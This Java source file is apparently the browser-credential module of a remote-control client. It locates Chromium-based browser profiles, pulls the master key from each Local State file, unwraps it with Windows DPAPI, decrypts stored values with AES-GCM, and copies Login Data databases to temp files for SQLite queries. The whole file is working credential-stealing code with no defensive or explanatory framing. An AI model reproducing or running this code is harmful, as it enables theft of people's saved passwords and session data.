package br.com.introcdc.connect.client.commands.security;

import com.google.gson.JsonObject;
import com.google.gson.JsonParser;
import com.sun.jna.platform.win32.Crypt32Util;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.ResultSet;
import java.sql.Statement;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.List;

public class ClientBrowserUtils {

    public static class BrowserProfile {
        public final String name;
        public final String userDataPath;

        public BrowserProfile(String name, String userDataPath) {
            this.name = name;
            this.userDataPath = userDataPath;
        }
    }

    public static List<BrowserProfile> findChromiumBrowsers() {
        List<BrowserProfile> browsers = new ArrayList<>();
        String localAppData = System.getenv("LOCALAPPDATA");
        String appData = System.getenv("APPDATA");
        if (localAppData == null || appData == null) return browsers;

        String[][] paths = {
                {"Chrome", localAppData + "\\Google\\Chrome\\User Data"},
                {"Edge", localAppData + "\\Microsoft\\Edge\\User Data"},
                {"Brave", localAppData + "\\BraveSoftware\\Brave-Browser\\User Data"},
                {"Opera", appData + "\\Opera Software\\Opera Stable"},
                {"Opera GX", appData + "\\Opera Software\\Opera GX Stable"},
                {"Vivaldi", localAppData + "\\Vivaldi\\User Data"},
                {"Chromium", localAppData + "\\Chromium\\User Data"},
        };

        for (String[] entry : paths) {
            File dir = new File(entry[1]);
            if (dir.exists() && new File(entry[1] + "\\Local State").exists()) {
                browsers.add(new BrowserProfile(entry[0], entry[1]));
            }
        }
        return browsers;
    }

    public static List<String> findProfiles(String userDataPath) {
        List<String> profiles = new ArrayList<>();
        File dir = new File(userDataPath);
        if (!dir.exists()) return profiles;

        if (new File(userDataPath, "Default").exists()) profiles.add("Default");
        File[] files = dir.listFiles();
        if (files != null) {
            for (File f : files) {
                if (f.isDirectory() && f.getName().matches("Profile \\d+")) {
                    profiles.add(f.getName());
                }
            }
        }
        if (profiles.isEmpty()) {
            if (new File(userDataPath, "Login Data").exists()) profiles.add("");
        }
        return profiles;
    }

    public static byte[] getMasterKey(String userDataPath) {
        try {
            File localState = new File(userDataPath, "Local State");
            if (!localState.exists()) return null;
            String json = new String(Files.readAllBytes(localState.toPath()), StandardCharsets.UTF_8);
            JsonObject root = new JsonParser().parse(json).getAsJsonObject();
            JsonObject osCrypt = root.getAsJsonObject("os_crypt");
            if (osCrypt == null) return null;
            String encryptedKeyB64 = osCrypt.get("encrypted_key").getAsString();
            byte[] encryptedKey = Base64.getDecoder().decode(encryptedKeyB64);
            byte[] dpApiBytes = Arrays.copyOfRange(encryptedKey, 5, encryptedKey.length);
            return Crypt32Util.cryptUnprotectData(dpApiBytes);
        } catch (Exception e) {
            return null;
        }
    }

    public static String decryptValue(byte[] encrypted, byte[] masterKey) {
        if (encrypted == null || encrypted.length < 3) return "";
        try {
            if (encrypted[0] == 'v' && encrypted[1] == '1' && (encrypted[2] == '0' || encrypted[2] == '1')) {
                if (encrypted.length < 15 || masterKey == null) return "[enc:v1x]";
                byte[] nonce = Arrays.copyOfRange(encrypted, 3, 15);
                byte[] ciphertext = Arrays.copyOfRange(encrypted, 15, encrypted.length);
                Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
                cipher.init(Cipher.DECRYPT_MODE, new SecretKeySpec(masterKey, "AES"), new GCMParameterSpec(128, nonce));
                return new String(cipher.doFinal(ciphertext), StandardCharsets.UTF_8);
            } else {
                byte[] decrypted = Crypt32Util.cryptUnprotectData(encrypted);
                return new String(decrypted, StandardCharsets.UTF_8);
            }
        } catch (Exception e) {
            return "[falha na descriptografia]";
        }
    }

    public static File copyToTemp(String srcPath) {
        try {
            File src = new File(srcPath);
            if (!src.exists()) return null;
            File temp = File.createTempFile("conn_", ".tmp");
            temp.deleteOnExit();
            try (FileInputStream fis = new FileInputStream(src);
                 FileOutputStream fos = new FileOutputStream(temp)) {
                byte[] buf = new byte[8192];
                int len;
                while ((len = fis.read(buf)) != -1) {
                    fos.write(buf, 0, len);
                }
            }
            return temp;
        } catch (Exception e) {
            return null;
        }
    }

    public static Connection connectDb(String dbPath) {
        File temp = copyToTemp(dbPath);
        if (temp == null) return null;
        try {
            Class.forName("org.sqlite.JDBC");
            return DriverManager.getConnection("jdbc:sqlite:" + temp.getAbsolutePath());
        } catch (Exception e) {
            return null;
        }
    }

    public static void closeQuietly(Connection conn) {
        if (conn != null) {
            try { conn.close(); } catch (Exception ignored) {}
        }
    }

    public static void closeQuietly(Statement stmt) {
        if (stmt != null) {
            try { stmt.close(); } catch (Exception ignored) {}
        }
    }

    public static void closeQuietly(ResultSet rs) {
        if (rs != null) {
            try { rs.close(); } catch (Exception ignored) {}
        }
    }
}
